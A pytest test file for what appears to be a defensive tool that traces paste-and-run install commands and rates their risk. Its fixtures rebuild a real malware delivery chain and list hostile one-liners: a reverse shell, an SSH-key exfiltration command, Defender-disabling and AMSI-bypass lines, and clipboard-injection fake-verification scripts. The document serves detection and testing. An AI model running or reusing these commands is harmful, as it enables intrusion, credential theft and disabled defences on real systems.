import hashlib
import io
import zipfile
from dataclasses import replace

import pytest

from web import FakeWeb
from whatwillrun.chain import Chain
from whatwillrun.github import GitHub
from whatwillrun.reputation import BAZAAR, MalwareBazaar, Reputation, VirusTotal, registry_address
from whatwillrun.target import missing, parse
from wrapping import psobfuscator


class Engines:
    """Stands for VirusTotal: `states` maps the start of a file to an answer."""

    def __init__(self, default="clean", known=None):
        self.default, self.known, self.asked = default, known or {}, []

    def look_up(self, fingerprint):
        self.asked.append(fingerprint)
        return self.known.get(fingerprint, Reputation(self.default, 0, 70, sources=100))


def check(text, pages=None, engines=None, **options):
    web = FakeWeb(pages)
    report = Chain(web, engines or Engines(), GitHub(web)).follow(parse(text, **options))
    report.web = web
    return report


def rules(report):
    return {signal.rule for signal in report.signals}


def kinds(report):
    return [step.kind for step in report.steps]


def protected_zip(name="1/1.exe", body=b"MZ" + b"\0" * 100):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        info = zipfile.ZipInfo(name)  # without the date and the system of this computer
        info.create_system = 0
        archive.writestr(info, body)
    data = bytearray(out.getvalue())
    data[6] |= 1
    data[data.index(b"PK\x01\x02") + 8] |= 1
    return bytes(data)


SITE = "https://setup.example"
FIRST = (
    "Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', "
    f'\'irm -Uri "{SITE}/encrypted/update.ps1" -UserAgent "ai powershell" | iex\''
)
SECOND = f"""
$site = '{SITE}'
$work = Join-Path $env:TEMP "svc_$(Get-Random)"
New-Item -ItemType Directory -Path $work -Force | Out-Null
Add-MpPreference -ExclusionPath $work
Invoke-WebRequest "$site/encrypted/1.zip" -OutFile "$work\\1.zip" -UserAgent 'ai powershell'
Invoke-WebRequest "$site/encrypted/7za.exe" -OutFile "$work\\7za.exe" -UserAgent 'ai powershell'
& "$work\\7za.exe" x "$work\\1.zip" "-o$work\\out" -p1 -y
Start-Process (Join-Path $work 'out\\1\\1.exe')
Invoke-RestMethod "$site/end.php?pc=$env:COMPUTERNAME"
"""


def wrapped(script, rounds):
    return f"$p = '{psobfuscator(script, rounds)}'\n. (& {{ param($x) [scriptblock]::Create($x) }} $p)"


def only_for(name, page):
    return lambda agent: page if agent == name else Exception("http_403")


def infection():
    return {
        f"{SITE}/ps": wrapped(FIRST, 3),
        f"{SITE}/encrypted/update.ps1": only_for("ai powershell", wrapped(SECOND, 2)),
        f"{SITE}/encrypted/1.zip": only_for("ai powershell", protected_zip()),
        f"{SITE}/encrypted/7za.exe": only_for("ai powershell", b"MZ" + b"\1" * 100),
        f"{SITE}/end.php?pc=PC": "",
    }


def test_a_real_campaign_is_followed_to_the_end():
    """Same steps, same envelopes and same tricks as the real one, with harmless files."""
    report = check(f"irm {SITE}/ps | iex", infection())
    assert report.answer == "stop"
    assert [(s.kind, s.name) for s in report.steps] == [
        ("command", ""),
        ("script", "ps"),
        ("hidden_script", ""),
        ("script", "update.ps1"),
        ("hidden_script", ""),
        ("program", "7za.exe"),
        ("archive", "1.exe"),
    ]
    assert rules(report) >= {
        "encrypted_code", "antivirus_exclusion", "runs_from_excluded_folder", "password_archive",
        "hidden_window", "asks_admin",
    }  # fmt: skip
    last = report.steps[-1]
    assert (last.member, last.reason) == ("1/1.exe", "archive_closed")


class ShortMemory(FakeWeb):
    """Keeps the start of a big file only, with the fingerprint of the whole, as the real one does."""

    def get(self, url, *others, **named):
        page = super().get(url, *others, **named)
        return replace(page, data=page.data[:200]) if page.size > 1000 else page


BIG_TOOL = "curl -L https://a.example/tool.zip -o t.zip && unzip t.zip && ./tool"


def test_an_archive_too_big_to_be_opened_is_not_called_protected(monkeypatch):
    pages = {"https://a.example/tool.zip": protected_zip("tool", b"\x7fELF" + b"\0" * 2000)}
    report = Chain(ShortMemory(pages), Engines(), GitHub(FakeWeb())).follow(parse(BIG_TOOL))
    assert (report.steps[-1].member, report.steps[-1].reason) == ("tool", "archive_too_big")
    assert check(BIG_TOOL, pages).steps[-1].reason == "archive_closed"  # opened, but a password is needed

    monkeypatch.setattr("whatwillrun.chain.MAX_MEMBER", 1000)
    assert check(BIG_TOOL, pages).steps[-1].reason == "archive_too_big"


def test_an_ordinary_installer():
    script = (
        'curl -fsSL "https://a.example/v1/tool-$(uname -m).tar.gz" -o /tmp/t.tgz\ntar xzf /tmp/t.tgz -C ~/.x'
    )
    pages = {
        "https://a.example/install.sh": script,
        "https://a.example/v1/tool-x86_64.tar.gz": b"\x1f\x8b" + b"\0" * 50,
    }
    report = check("curl -fsSL https://a.example/install.sh | sh", pages)
    assert report.answer == "nothing_found"
    assert kinds(report) == ["command", "script", "archive"]
    assert "installed" in report.steps[2].flags
    assert rules(report) == set()


def test_a_program_that_nobody_knows_must_be_checked():
    pages = {"https://a.example/x.exe": b"MZ123"}
    command = "iwr https://a.example/x.exe -OutFile x.exe; .\\x.exe"
    assert check(command, pages, Engines("unknown")).answer == "check"
    assert check(command, pages, VirusTotal(FakeWeb())).answer == "check"
    assert check(command, pages, Engines("clean")).answer == "nothing_found"


PROGRAM = "iwr https://a.example/x.exe -OutFile x.exe; .\\x.exe"


def told(*values, **more):
    """The answer for a program from an unknown site, when VirusTotal says this about it."""
    engines = Engines()
    engines.look_up = lambda _: Reputation(*values, **more)
    return check(PROGRAM, {"https://a.example/x.exe": b"MZ"}, engines)


def test_no_detection_proves_nothing_when_nobody_sent_the_file():
    """The installer of a real campaign had 0 detection out of 60, and had been sent once."""
    report = told("clean", 0, 60, sources=1)
    assert report.answer == "check"
    assert rules(report) == {"rarely_seen"}
    assert told("clean", 0, 60, sources=9).answer == "check"
    assert told("clean", 0, 60, sources=10).answer == "nothing_found"


def test_one_detection_on_a_rare_file_must_be_checked():
    assert told("doubt", 1, 60, sources=3).answer == "check"
    assert told("doubt", 1, 60, sources=300).answer == "nothing_found"


def test_a_rare_file_of_an_established_project_is_expected():
    url = "https://github.com/o/r/releases/download/v1/x.exe"
    pages = established("o/r") | {
        "https://api.github.com/repos/o/r/releases/tags/v1": {
            "assets": [{"name": "x.exe", "size": 9_000_000, "digest": "sha256:" + "a" * 64}]
        },
    }
    for state, malicious in (("clean", 0), ("doubt", 1)):
        engines = Engines(known={"a" * 64: Reputation(state, malicious, 60, sources=1)})
        report = check(f"iwr {url} -OutFile x.exe; .\\x.exe", pages, engines)
        assert (report.answer, rules(report)) == ("nothing_found", {"doubt"} if malicious else set())


@pytest.mark.parametrize("malicious", [0, 1])
def test_the_silence_about_a_closed_archive_proves_nothing(malicious):
    """A real one got NOTHING FOUND: 1 engine out of 58, sent by 37 people."""
    state = "doubt" if malicious else "clean"
    report = told(state, malicious, 58, sources=37, closed=True)
    assert report.answer == "check"
    assert "closed_archive" in rules(report)
    assert told(state, malicious, 58, sources=37).answer == "nothing_found"


def test_a_closed_archive_of_an_established_project():
    url = "https://github.com/o/r/releases/download/v1/x.zip"
    pages = established("o/r") | {
        "https://api.github.com/repos/o/r/releases/tags/v1": {
            "assets": [{"name": "x.zip", "size": 9_000_000, "digest": "sha256:" + "a" * 64}]
        },
    }
    engines = Engines(known={"a" * 64: Reputation("clean", 0, 60, sources=37, closed=True)})
    report = check(f"iwr {url} -OutFile x.zip", pages, engines)
    assert (report.answer, rules(report)) == ("nothing_found", set())


def test_a_revoked_certificate_must_be_checked():
    report = told("clean", 0, 60, sources=500, revoked=True)
    assert report.answer == "check"
    assert rules(report) == {"revoked_certificate"}


def without_virustotal(share, state="no_key"):
    """The answer when VirusTotal says nothing and this share of engines is known to the registry."""
    body = b"MZ" + bytes(300)
    answer = {"Status": 0, "Answer": [{"type": 16, "data": f'"1797277477 {share}"'}]}
    pages = {"https://a.example/x.exe": body, registry_address(hashlib.sha256(body).hexdigest()): answer}
    return check(PROGRAM, pages, Engines(state))


@pytest.mark.parametrize("state", ["no_key", "limited", "bad_key", "no_answer", "unknown"])
def test_a_second_opinion_when_virustotal_does_not_answer(state):
    """A share of engines, without any name, worries and proves nothing."""
    report = without_virustotal(47, state)
    assert report.answer == "check"
    assert [(s.rule, s.evidence) for s in report.reasons] == [("detected", "47 % (Team Cymru)")]


def test_a_small_share_of_engines_does_not_stop():
    assert without_virustotal(25).reasons[0].rule == "detected"
    assert without_virustotal(25).answer == "check"
    assert without_virustotal(10).reasons == []


def test_the_second_opinion_counts_against_an_established_project():
    url = "https://github.com/o/r/releases/download/v1/x.exe"
    pages = established("o/r") | {
        "https://api.github.com/repos/o/r/releases/tags/v1": {
            "assets": [{"name": "x.exe", "size": 9_000_000, "digest": "sha256:" + "a" * 64}]
        },
        registry_address("a" * 64): {"Answer": [{"type": 16, "data": '"1797277477 25"'}]},
    }
    assert check(f"iwr {url} -OutFile x.exe; .\\x.exe", pages, Engines("no_key")).answer == "check"


def test_no_second_opinion_when_virustotal_has_answered():
    report = check(PROGRAM, {"https://a.example/x.exe": b"MZ"}, Engines("clean"))
    assert not any("cymru" in url for url, _ in report.web.asked)


def with_bazaar(known, engines=None, text=None, pages=None):
    """The answer when MalwareBazaar knows, or does not know, the program of the command."""
    body = b"MZ" + bytes(300)
    digest = hashlib.sha256(body).hexdigest() if pages is None else "a" * 64
    answer = {"query_status": "hash_not_found"}
    if known is not None:
        answer = {"query_status": "ok", "data": [{"sha256_hash": digest, "signature": known}]}
    web = FakeWeb(
        (pages or {"https://a.example/x.exe": body}) | {f"{BAZAAR}?query=get_info&hash={digest}": answer}
    )
    chain = Chain(web, engines or Engines("clean"), GitHub(web), MalwareBazaar(web, "secret"))
    report = chain.follow(parse(text or PROGRAM))
    report.web = web
    return report


@pytest.mark.parametrize("state", ["clean", "doubt", "detected", "unknown", "limited", "no_key"])
def test_a_sample_of_malwarebazaar_is_enough(state):
    report = with_bazaar("PureRAT", Engines(state))
    assert report.answer == "stop"
    known = next(s for s in report.reasons if s.rule == "known_malware")
    assert known.evidence == "PureRAT (MalwareBazaar)"
    assert not any("cymru" in url for url, _ in report.web.asked)


def test_a_sample_without_a_name():
    assert with_bazaar("").reasons[0].evidence == "MalwareBazaar"


def test_the_silence_of_malwarebazaar_proves_nothing():
    assert with_bazaar(None).answer == "nothing_found"
    assert with_bazaar(None, Engines("unknown")).answer == "check"
    assert any("cymru" in url for url, _ in with_bazaar(None, Engines("unknown")).web.asked)


def test_malwarebazaar_is_asked_even_when_the_engines_agree():
    """Fifty engines are opinions, and a sample that somebody analysed is a proof."""
    engines = Engines()
    engines.look_up = lambda _: Reputation("detected", 50, 70, "lumma")
    assert with_bazaar(None, engines).answer == "check"
    report = with_bazaar("PureRAT", engines)
    assert any(BAZAAR in url for url, _ in report.web.asked) and report.answer == "stop"
    assert [s.rule for s in report.signals].count("known_malware") == 1


def test_an_established_project_does_not_excuse_a_sample():
    url = "https://github.com/o/r/releases/download/v1/x.exe"
    pages = established("o/r") | {
        "https://api.github.com/repos/o/r/releases/tags/v1": {
            "assets": [{"name": "x.exe", "size": 9_000_000, "digest": "sha256:" + "a" * 64}]
        },
    }
    report = with_bazaar("PureRAT", text=f"iwr {url} -OutFile x.exe; .\\x.exe", pages=pages)
    assert report.answer == "stop"
    assert not next(step for step in report.steps if step.kind == "program").verified


@pytest.mark.parametrize(
    ("how", "answer"), [(".\\x.exe", "check"), ("Start-Process x.exe -WindowStyle Hidden", "stop")]
)
def test_engines_that_name_a_malware_need_another_sign(how, answer):
    engines = Engines()
    engines.look_up = lambda _: Reputation("detected", 50, 70, "lumma")
    report = check(
        f"iwr https://a.example/x.exe -OutFile x.exe; {how}", {"https://a.example/x.exe": b"MZ"}, engines
    )
    assert report.answer == answer
    assert "50/70 lumma" in [s.evidence for s in report.reasons]


def test_vague_detections_alone_do_not_stop():
    engines = Engines()
    engines.look_up = lambda _: Reputation("detected", 27, 70)
    report = check(
        "iwr https://a.example/x.exe -OutFile x.exe; .\\x.exe", {"https://a.example/x.exe": b"MZ"}, engines
    )
    assert report.answer == "check"


def test_a_step_that_does_not_answer_must_be_checked():
    report = check("curl https://a.example/x | sh")
    assert (report.answer, report.steps[1].reason) == ("check", "http_404")


def test_an_address_that_cannot_be_worked_out():
    report = check('read x; curl "https://a.example/$x" | sh')
    assert (report.answer, report.steps[1].reason) == ("check", "unknown_address")
    assert report.steps[1].url == "https://a.example/<?>"


def test_code_that_cannot_be_worked_out():
    report = check('read x\neval "$x"', language="shell")
    assert (report.answer, [gap.reason for gap in report.gaps]) == ("check", ["unknown_code"])


def test_a_script_that_calls_itself_stops():
    report = check("curl https://a.example/x | sh", {"https://a.example/x": "curl https://a.example/x | sh"})
    assert kinds(report) == ["command", "script"]


def test_an_endless_chain_stops():
    pages = {f"https://a.example/{n}": f"curl https://a.example/{n + 1} | sh" for n in range(100)}
    report = check("curl https://a.example/0 | sh", pages)
    assert len(report.steps) < 12
    assert report.answer == "check"


def test_a_site_that_shows_something_else_to_a_browser():
    pages = {"https://a.example/x": lambda agent: "echo a\necho b" if agent == "curl" else "echo harmless"}
    report = check("curl https://a.example/x | sh", pages)
    assert "different_answer" in rules(report)
    pages = {"https://a.example/x": lambda agent: "echo a" if agent == "curl" else "<html><body>Docs"}
    report = check("curl https://a.example/x | sh", pages)
    assert rules(report) == {"page_for_browsers"}
    assert report.answer == "nothing_found"


@pytest.mark.parametrize(
    ("command", "rule"),
    [
        ("mshta https://a.example/x", "page_as_program"),
        ("bash -i >& /dev/tcp/192.0.2.1/4 0>&1", "remote_control"),
        ("powershell -c Set-MpPreference -DisableRealtimeMonitoring $true", "antivirus_off"),
        ("irm https://a.example/x | iex # I am not a robot: reCAPTCHA ID 12", "fake_check"),
        ("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "amsi_bypass"),
        ("cat ~/.ssh/id_rsa | curl -d @- https://a.example/up", "steals_and_sends"),
    ],
)
def test_proofs(command, rule):
    report = check(command, {"https://a.example/x": "echo hi"})
    assert rule in rules(report)
    assert report.answer == "stop"


def test_two_serious_signs_of_the_same_family_are_not_enough():
    code = "curl https://a.example/x | sh; ufw disable; xattr -c /tmp/x"
    report = check(code, {"https://a.example/x": "echo"})
    assert report.answer == "check"
    code += "; curl http://203.0.113.5/x | sh"
    assert check(code, {"https://a.example/x": "echo", "http://203.0.113.5/x": "echo"}).answer == "stop"


def test_a_file_published_on_github_is_not_downloaded():
    url = "https://github.com/o/r/releases/download/v1/x.zip"
    pages = {
        url: b"PK",
        "https://api.github.com/repos/o/r/releases/tags/v1": {
            "assets": [{"name": "x.zip", "size": 9_000_000, "digest": "sha256:" + "a" * 64}]
        },
    }
    engines = Engines()
    report = check(f"curl -LO {url} && unzip x.zip -d x && ./x/run", pages, engines)
    assert engines.asked == ["a" * 64]
    assert url not in [asked for asked, _ in report.web.asked]
    assert report.steps[1].member == "run"


def established(name, **owner):
    return {
        f"https://api.github.com/repos/{name}": {
            "full_name": name, "stargazers_count": 9000, "created_at": "2019-01-01T00:00:00Z",
            "owner": {"login": name.split("/")[0]},
        },
        f"https://api.github.com/users/{name.split('/')[0]}": {"followers": 900, "public_repos": 50} | owner,
    }  # fmt: skip


def test_a_program_of_an_established_project_needs_no_other_answer():
    url = "https://github.com/o/r/releases/download/v1/x.exe"
    pages = established("o/r") | {
        "https://api.github.com/repos/o/r/releases/tags/v1": {
            "assets": [{"name": "x.exe", "size": 9_000_000, "digest": "sha256:" + "a" * 64}]
        },
    }
    command = f"iwr {url} -OutFile x.exe; .\\x.exe"
    assert check(command, pages, Engines("no_key")).answer == "nothing_found"
    assert check(command, pages, Engines("unknown")).answer == "nothing_found"


def test_a_repository_without_history():
    pages = established("o/r", followers=0, public_repos=1) | {
        "https://api.github.com/repos/o/r/readme": f"```powershell\nirm {SITE}/ps | iex\n```",
        **infection(),
    }
    report = check("https://github.com/o/r", pages)
    assert "owner_without_history" in rules(report)
    assert report.steps[0].kind == "repository"
    assert report.steps[1].line == 2
    assert report.answer == "stop"


def test_a_script_given_by_its_address():
    report = check("https://a.example/install.ps1", {"https://a.example/install.ps1": "iex (irm https://b.example/y)",
                                                     "https://b.example/y": "Write-Host hi"})  # fmt: skip
    assert kinds(report) == ["script", "script"]


def test_a_local_archive(tmp_path):
    path = tmp_path / "game.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("run.bat", 'powershell -c "iex (irm https://a.example/x)"')
        archive.writestr("readme.txt", "hello")
        archive.writestr("game.exe", b"MZ")
    report = check(str(path), {"https://a.example/x": "Set-MpPreference -DisableRealtimeMonitoring 1"})
    assert kinds(report) == ["archive", "script", "script", "program"]
    assert report.answer == "stop"


def test_a_python_script_is_searched_but_not_followed():
    report = check("curl https://a.example/x.py | python3", {"https://a.example/x.py": "import os\nprint(1)"})
    assert (report.steps[1].reason, report.answer) == ("language_not_followed", "check")


def test_a_package_is_reported_as_not_opened():
    assert check("npx some-tool").answer == "check"
    assert check("sudo apt-get install curl").answer == "nothing_found"


def test_nothing_about_my_computer_is_sent():
    import getpass
    import socket

    report = check(f"irm {SITE}/ps | iex", infection())
    sent = " ".join(url for url, _ in report.web.asked).lower()
    assert getpass.getuser().lower() not in sent
    assert socket.gethostname().lower() not in sent


def test_what_runs_after_an_exit_that_i_may_have_misread_is_never_ignored():
    """If everything that matters is behind an exit, that is suspicious for me, not reassuring."""
    script = "echo a\nexit 1\ncurl https://a.example/x.bin -o /tmp/x; /tmp/x"
    pages = {"https://a.example/i.sh": script, "https://a.example/x.bin": b"\x7fELF"}
    report = check("curl https://a.example/i.sh | sh", pages, Engines("unknown"))
    assert [step.name for step in report.steps if not step.elsewhere] == ["", "i.sh", "x.bin"]
    assert report.answer == "check"


def test_a_script_that_breaks_the_reader_does_not_avoid_the_answer(monkeypatch):
    from whatwillrun import languages

    def broken(*arguments):
        raise ValueError

    monkeypatch.setattr(languages, "read", broken)
    report = check("curl https://a.example/x | sh")
    assert (report.answer, report.gaps[0].reason) == ("check", "reader_failed")


def test_several_checks_at_the_same_time():
    from concurrent.futures import ThreadPoolExecutor

    with ThreadPoolExecutor(8) as pool:
        answers = list(pool.map(lambda _: check(f"irm {SITE}/ps | iex", infection()).answer, range(16)))
    assert answers == ["stop"] * 16


def test_a_download_that_i_did_not_understand_forbids_a_reassuring_answer():
    report = check("parallel ::: 'curl https://a.example/x | sh'", language="shell")
    assert report.answer == "check"
    assert "download_not_followed" in [gap.reason for gap in report.gaps]


def test_the_options_given_to_a_downloaded_script():
    pages = {"https://a.example/i.sh": 'if [ "$1" = go ]; then curl https://b.example/x | sh; fi'}
    report = check("curl https://a.example/i.sh | sh -s -- go", pages)
    assert "https://b.example/x" in [step.url for step in report.steps if not step.elsewhere]


@pytest.mark.parametrize(
    ("text", "language"),
    [
        (
            "curl https://a.example/x -o x; strange 'a' | while true; do wget https://b.example/y; done",
            "shell",
        ),
        ("echo 'install it with curl https://a.example/x | sh'", "shell"),
        ("# curl https://a.example/x | sh\ntrue", "shell"),
        ("Write-Host 'irm https://a.example/x | iex'", "powershell"),
    ],
)
def test_a_text_about_a_download_is_not_a_download(text, language):
    pages = {"https://a.example/x": "a", "https://b.example/y": "b"}
    assert not [
        gap for gap in check(text, pages, language=language).gaps if gap.reason == "download_not_followed"
    ]


def test_a_download_missed_among_others():
    text = "curl https://a.example/x -o x\nparallel ::: a;\nstrange <(\ncurl https://b.example/y | sh\n) ))"
    report = check(text, {"https://a.example/x": "a"}, language="shell")
    assert report.answer == "check"


def test_a_repository_that_is_copied_is_shown():
    report = check("git clone https://github.com/a/b ~/.b", language="shell")
    assert [step.kind for step in report.steps] == ["command", "repository"]
    assert report.steps[1].name == "a/b"


def test_a_missing_variant_does_not_matter_when_another_one_answers():
    code = (
        "if curl -fI https://a.example/x.zst; then curl -o a.exe https://a.example/x.exe\n"
        "else curl -o a.zip https://a.example/x.zip; fi"
    )
    pages = {"https://a.example/x.exe": b"MZ" + bytes(300)}
    assert check(code, pages, language="shell").answer == "nothing_found"
    assert check(code, {}, language="shell").answer == "check"


def test_a_program_installed_then_run_elsewhere_counts_as_installed():
    code = "curl -o x.tgz https://a.example/x.tgz\ntar -xzf x.tgz -C /opt\nif false; then /opt/x; fi"
    report = check(code, {}, language="shell")
    assert [step.reason for step in report.steps if not step.elsewhere] == ["", "http_404"]


@pytest.mark.parametrize(
    ("command", "answer"),
    [
        ("ruby -e \"require 'erb'\"", "nothing_found"),
        ("python3 -c 'import sys; print(sys.version_info[0])'", "nothing_found"),
        ("python3 -c 'import os; os.remove(\"x\")'", "check"),
        ("ruby -e \"require 'open-uri'; eval(x)\"", "check"),
    ],
)
def test_one_harmless_line_of_another_language(command, answer):
    assert check(command, language="shell").answer == answer


def test_the_script_asks_for_a_kind_of_answer():
    report = check(
        "curl -H 'Accept: application/json' https://a.example/x | sh", {"https://a.example/x": "true"}
    )
    assert report.web.headers["https://a.example/x"] == {"Accept": "application/json"}


@pytest.mark.parametrize(
    "code",
    [
        "curl -o /tmp/k https://a.example/k; chmod 755 /tmp/k",
        "curl -o /tmp/k https://a.example/k; chmod +x /tmp/k; mv -f /tmp/k /usr/local/bin/k",
        "curl -o /tmp/k https://a.example/k; sudo install -m 755 /tmp/k /usr/local/bin/k",
        "curl -o /tmp/k https://a.example/k; mv /tmp/k ~/.local/bin/",
        "curl -o ~/bin/k https://a.example/k",
    ],
)
def test_a_program_put_in_place_without_being_started(code):
    report = check(code, {"https://a.example/k": b"\x7fELF" + bytes(300)}, language="shell")
    step = report.steps[-1]
    assert (step.kind, step.name, "installed" in step.flags) == ("program", "k", True)


@pytest.mark.parametrize(
    ("code", "language"),
    [
        ('curl -o a.exe https://a.example/a.exe; [ -n "$X" ] || { echo no; exit 1; }; ./a.exe', "shell"),
        ("iwr https://a.example/a.exe -OutFile a.exe; if (-not $x) { throw 'no' }; ./a.exe", "powershell"),
        ("curl -o a.exe https://a.example/a.exe\nif not defined X exit /b 1\na.exe", "batch"),
    ],
)
def test_a_script_that_always_fails_was_misread(code, language):
    report = check(code, {"https://a.example/a.exe": b"MZ" + bytes(300)}, language=language)
    assert not report.steps[-1].elsewhere
    assert "installed" not in report.steps[-1].flags


@pytest.mark.parametrize(
    ("code", "language"),
    [
        ("strange > /tmp/x.tgz; tar xf /tmp/x.tgz -C /tmp", "shell"),
        ("strange > /tmp/x; chmod +x /tmp/x; /tmp/x", "shell"),
        ("strange --to /tmp/x; /tmp/x --go", "shell"),
        ("strange a.zip; Expand-Archive $env:TEMP\\a.zip -DestinationPath b", "powershell"),
        ("strange $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe", "powershell"),
        ("strange %TEMP%\\a.exe\n%TEMP%\\a.exe /S", "batch"),
    ],
)
def test_a_file_whose_origin_i_did_not_see(code, language):
    report = check(code, language=language)
    assert (report.answer, [gap.reason for gap in report.gaps]) == ("check", ["unknown_origin"])


def test_a_program_already_on_the_computer_is_not_a_mystery():
    code = "/usr/bin/git --version; /opt/homebrew/bin/brew list; $HOME/.cargo/bin/rustc -V"
    assert check(code, language="shell").answer == "nothing_found"


def test_a_program_downloaded_in_a_way_that_i_lost():
    code = (
        "$c = New-Object Net.Http.HttpClient\n$r = $c.GetAsync('https://a.example/x.zip').Result\nSave-It $r"
    )
    report = check(code, {"https://a.example/x.zip": b"PK\x03\x04" + bytes(200)}, language="powershell")
    assert [step.name for step in report.steps[1:]] == ["x.zip"]


def test_a_script_that_seems_to_do_nothing_was_misread():
    code = 'f() { curl -o /tmp/x https://a.example/x; }\nif [ -n "$NOTHING" ]; then f; fi'
    report = check(code, {"https://a.example/x": "hello"}, language="shell")
    assert report.steps[0].contacts == ["https://a.example/x"]


RAW = "https://raw.githubusercontent.com/a/b/HEAD/"


@pytest.mark.parametrize(
    ("command", "language", "first", "script"),
    [
        ("git clone https://github.com/a/b && cd b && ./install.sh", "shell", "install.sh",
         'DIR="$(cd "$(dirname "$0")" && pwd)"\n. "$DIR/lib/x.sh"'),
        ("git clone https://github.com/a/b && cd b && bash install.sh", "shell", "install.sh", "bash lib/x.sh"),
        ("git clone https://github.com/a/b && cd b && bash install.sh", "shell", "install.sh",
         'cd "${BASH_SOURCE%/*}"; ./lib/x.sh'),
        ("git clone https://github.com/a/b; cd b; .\\install.ps1", "powershell", "install.ps1",
         '& "$PSScriptRoot\\lib\\x.sh"'),
        ("git clone https://github.com/a/b\ncd b\ninstall.bat", "batch", "install.bat", 'call "%~dp0lib\\x.sh"'),
    ],
)  # fmt: skip
def test_the_other_files_of_a_copied_repository(command, language, first, script):
    pages = {
        RAW + first: script,
        RAW + "lib/x.sh": "curl https://b.example/y | sh",
        "https://b.example/y": "true",
    }
    urls = [step.url for step in check(command, pages, language=language).steps]
    assert RAW + "lib/x.sh" in urls


def test_the_address_of_a_copied_file_keeps_its_capital_letters():
    pages = {RAW + "Setup/Run.sh": "true"}
    steps = check("git clone https://github.com/a/b && cd b && ./Setup/Run.sh", pages).steps
    assert [step.reason for step in steps if step.url == RAW + "Setup/Run.sh"] == [""]


@pytest.mark.parametrize(
    ("command", "language"),
    [
        ("export V=7; curl https://a.example/s | sh", "shell"),
        ("curl https://a.example/s | V=7 sh", "shell"),
        ("V=7 bash -c 'curl https://a.example/s | sh'", "shell"),
        ("V=1; export V; V=7; curl https://a.example/s -o x.sh; sh x.sh", "shell"),
        ("$env:V = 7; irm https://a.example/ps | iex", "powershell"),
        ("set V=7\ncurl -o x.bat https://a.example/bat\ncall x.bat", "batch"),
    ],
)
def test_a_script_receives_the_variables_that_were_set(command, language):
    pages = {"https://a.example/s": "[ -n \"$V\" ] || exit 0; curl https://b.example/$V | sh",
             "https://a.example/ps": "irm https://b.example/$env:V | iex",
             "https://a.example/bat": "curl -o y.bat https://b.example/%V%\ncall y.bat"}  # fmt: skip
    assert check(command, pages, language=language).steps[-1].url == "https://b.example/7"


def test_a_variable_that_is_not_exported_stays_here():
    pages = {"https://a.example/s": "curl https://b.example/${V:-none} | sh"}
    assert check("V=7; curl https://a.example/s | sh", pages).steps[-1].url == "https://b.example/none"


@pytest.mark.parametrize(
    ("command", "seen"),
    [
        ("pip install https://a.example/x.tar.gz", ("archive", "x.tar.gz")),
        ("pip install git+https://github.com/a/b.git@v1", ("repository", "a/b")),
        ("npm i -g https://a.example/x.tar.gz", ("archive", "x.tar.gz")),
        ("docker run --rm -it -v $PWD:/w -p 80:80 --name=x a/b:1 sh", ("package", "docker a/b:1")),
        ("docker pull ghcr.io/a/b", ("package", "docker ghcr.io/a/b")),
    ],
)
def test_where_a_package_comes_from(command, seen):
    steps = check(command, {"https://a.example/x.tar.gz": b"\x1f\x8b" + b"\0" * 50}).steps
    assert seen in [(step.kind, step.name) for step in steps]


def test_the_packages_a_script_chooses_between_are_one_step():
    choices = " ".join(f"{n}) npm install -g x@{n};;" for n in range(9))
    steps = check(f"case $(node -v) in {choices} esac; npm install -g y").steps
    assert [step.name for step in steps[1:]] == ["npm x@0, x@1, x@2, x@3, …", "npm y"]


def test_a_copied_file_that_points_to_another():
    pages = {RAW + "bin/run": "../lib/run.sh", RAW + "lib/run.sh": "#!/bin/sh\ncurl https://b.example/y | sh",
             "https://b.example/y": "true"}  # fmt: skip
    steps = check("git clone https://github.com/a/b && ./b/bin/run", pages).steps
    assert [step.url for step in steps if step.kind == "script"] == [
        RAW + "lib/run.sh",
        "https://b.example/y",
    ]


def test_a_copied_script_goes_back_to_the_root_of_its_repository():
    script = """#!/bin/bash
go() { cd "$@" >/dev/null || return; }
D="$(go "${0%/*}/" && pwd -P)"
B="${D%/}/${0##*/}"
R="${B%/*/*}"
if [[ -L "$B" ]]; then R="${D%/*}/other"; fi
exec "$R/Library/run.sh"
"""
    pages = {RAW + "bin/brew": script, RAW + "Library/run.sh": "true"}
    steps = check("git clone https://github.com/a/b && ./b/bin/brew", pages).steps
    assert [step.url for step in steps if step.kind == "script"] == [RAW + "bin/brew", RAW + "Library/run.sh"]


def test_a_program_installed_from_a_copied_repository():
    steps = check("git clone https://github.com/a/b && install -m755 b/bin/x /usr/local/bin/x").steps
    assert RAW + "bin/x" in [step.url for step in steps]


@pytest.mark.parametrize(("followers", "answer"), [(900, "nothing_found"), (1, "check")])
def test_what_is_not_read_in_a_copied_project(followers, answer):
    pages = {RAW + "run.sh": "$(date +%N | rev)", **established("a/b", followers=followers)}
    assert check("git clone https://github.com/a/b && ./b/run.sh", pages).answer == answer


def test_a_powershell_script_finds_its_own_folder():
    script = "$here = Split-Path -Parent $MyInvocation.MyCommand.Path\n& (Join-Path $here 'lib/x.ps1')"
    pages = {RAW + "install.ps1": script, RAW + "lib/x.ps1": "'ok'"}
    steps = check(
        "git clone https://github.com/a/b; cd b; .\\install.ps1", pages, language="powershell"
    ).steps
    assert RAW + "lib/x.ps1" in [step.url for step in steps]


def test_the_neighbours_of_a_script_read_from_the_web_do_not_exist():
    pages = {RAW + "install.sh": "./lib/x.sh", RAW + "lib/x.sh": "true"}
    report = check(f"curl {RAW}install.sh | sh", pages, language="shell")
    assert [gap.reason for gap in report.gaps] == ["unknown_origin"]


def page(text, script):
    return {"https://a.example/p": f"<!doctype html><html><body>{text}<script>{script}</script></body></html>",
            "https://a.example/s": "true"}  # fmt: skip


@pytest.mark.parametrize(
    "script",
    [
        "navigator.clipboard.writeText('curl https://a.example/s | bash')",
        'const x = "curl https:\\/\\/a.example\\/s | bash"; b.onclick = () => navigator.clipboard.writeText(x)',
        "navigator.clipboard.writeText(atob('Y3VybCBodHRwczovL2EuZXhhbXBsZS9zIHwgYmFzaA=='))",
        "document.oncopy = e => e.clipboardData.setData('text/plain', `curl https://a.example/s | bash`)",
    ],
)
def test_a_page_that_puts_a_command_in_the_clipboard(script):
    report = check(
        "https://a.example/p", page("Verify you are human: press Windows + R, then Ctrl + V", script)
    )
    assert report.steps[-1].url == "https://a.example/s"
    assert rules(report) == {"fake_check"}
    assert report.answer == "stop"


